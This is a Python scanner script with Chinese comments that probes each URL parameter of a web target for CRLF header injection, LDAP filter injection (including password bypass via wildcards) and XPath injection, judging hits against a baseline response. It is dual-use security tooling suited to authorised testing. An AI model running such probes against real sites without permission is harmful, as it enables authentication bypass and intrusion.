# -*- coding: utf-8 -*-
"""hdr_inject.py —— 头注入 / LDAP / XPath 三合一（小白版：只填一个 URL）

三类"非 SQL"的注入一次跑完：
  crlf  —— 参数进了响应头（Location、Set-Cookie），能塞换行就能塞假头
  ldap  —— 登录框参数进了 LDAP 过滤条件，塞通配符就能绕过密码
  xpath —— 参数进了 XPath，塞单引号会报错，塞 or 1=1 会全真
判据都是"和正常响应比"：多了注入头 / 内容明显变了 / 冒出异常关键字。
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from vuln_common import *   # noqa: F401,F403

KINDS = {
    "crlf": CRLF_PAYLOADS,
    "ldap": LDAP_PAYLOADS,
    "xpath": XPATH_PAYLOADS,
}
ERR_RX = re.compile(r"(XPath|LDAP|MSXML|invalid filter|NamingException|javax\.naming"
                    r"|SimpleXMLElement|Filter\s*=|compilation error)", re.I)
OK_RX = re.compile(r"(login success|welcome|登录成功|authenticated|role=admin)", re.I)
HEAD_MARK = "W7XK"


def judge(kind, base, r, pl):
    low = {k.lower(): str(v) for k, v in (r.headers or {}).items()}
    if kind == "crlf":
        for k, v in low.items():
            if "injected" in k or HEAD_MARK.lower() in v.lower():
                return "high", "响应头里多出 %s: %s" % (k, v[:40])
        if "Injected:" in r.text and pl:
            return "mid", "头写进了 body"
        return None, None
    hit = ERR_RX.search(r.text or "")
    if hit and not ERR_RX.search(base.text or ""):
        return "mid", "出现异常：" + hit.group(0)[:40]
    if kind == "ldap":
        okm = OK_RX.search(r.text or "")
        if okm and not OK_RX.search(base.text or ""):
            return "high", "疑似绕过成功：" + okm.group(0)[:30]
        if abs(len(r.text) - len(base.text)) > max(60, int(len(base.text) * 0.3)):
            return "low", "响应长度变了 %d 到 %d" % (len(base.text), len(r.text))
    if kind == "xpath" and abs(len(r.text) - len(base.text)) > max(60, int(len(base.text) * 0.3)):
        return "low", "响应长度变了 %d 到 %d" % (len(base.text), len(r.text))
    return None, None


def scan(args):
    p = mk_probe(args)
    kinds = ["crlf", "ldap", "xpath"] if args.kind == "auto" else [args.kind]
    if not args.quiet:
        info(param_line(p))
        info("要测的类别: %s" % ", ".join(kinds))
    rows = []
    for param in p.params:
        base = p.baseline(param)
        if base.status == 0:
            bad("参数 %s 请求失败，跳过" % param)
            continue
        bval = p.base_value(param)
        for kind in kinds:
            for name, pl in KINDS[kind]:
                if kind == "crlf":
                    r = http_noredirect(build_url(p.url, param, bval + pl),
                                        timeout=p.timeout, headers=p.headers,
                                        cookies=p.cookies, proxy=p.proxy)
                else:
                    r = p.send(param, bval + pl)
                if r.status == 0:
                    continue
                lvl, ev = judge(kind, base, r, pl)
                if lvl:
                    rows.append(verdict(lvl, kind, "%s（%s）" % (kind.upper(), name),
                                        param, pl, ev))
                    if lvl == "high":
                        ok("%s：%s 命中" % (param, kind))
                        break
            else:
                warn("%s：%s 没动静" % (param, kind))
            if any(x["param"] == param and x["cat"] == kind and x["level"] == "high" for x in rows):
                continue
    return rows


def main():
    ap = base_parser("头注入 / LDAP / XPath 三合一：只填 --url")
    ap.add_argument("--kind", default="auto", choices=["auto", "crlf", "ldap", "xpath"],
                    help="auto=三类都测")
    a = ap.parse_args()
    return done(scan(a), a, "头注入 / LDAP / XPath 结论")


if __name__ == "__main__":
    sys.exit(main())
